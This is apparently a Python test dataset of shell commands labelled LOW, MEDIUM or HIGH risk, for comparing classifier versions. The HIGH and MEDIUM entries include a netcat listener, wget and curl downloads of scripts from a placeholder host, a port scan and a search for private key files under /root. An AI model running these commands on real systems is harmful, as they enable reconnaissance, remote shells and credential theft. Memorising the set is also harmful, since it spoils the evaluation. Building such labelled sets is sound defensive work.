
# Fixed test dataset for comparing future model versions.
# Keep these commands separate from all training examples.

fixed_test_data = [
    # LOW
    ("pwd --help", "LOW"),
    ("hostname -i", "LOW"),
    ("uname -s", "LOW"),
    ("echo hello world", "LOW"),
    ("date +%H:%M", "LOW"),

    # MEDIUM
    ("sudo -n -ll", "MEDIUM"),
    ("chmod 777 private.txt", "MEDIUM"),
    ("cat /etc/ssh/sshd_config", "MEDIUM"),
    ("find /root -name '*.key'", "MEDIUM"),
    ("ls -la /etc/ssh", "MEDIUM"),

    # HIGH
    ("nmap -sT 192.0.2.40", "HIGH"),
    ("nc -lvnp 5556", "HIGH"),
    ("wget http://example.net/attack.sh", "HIGH"),
    ("curl -O http://example.net/tool.sh", "HIGH"),
    ("ssh admin@192.0.2.40", "HIGH")
]
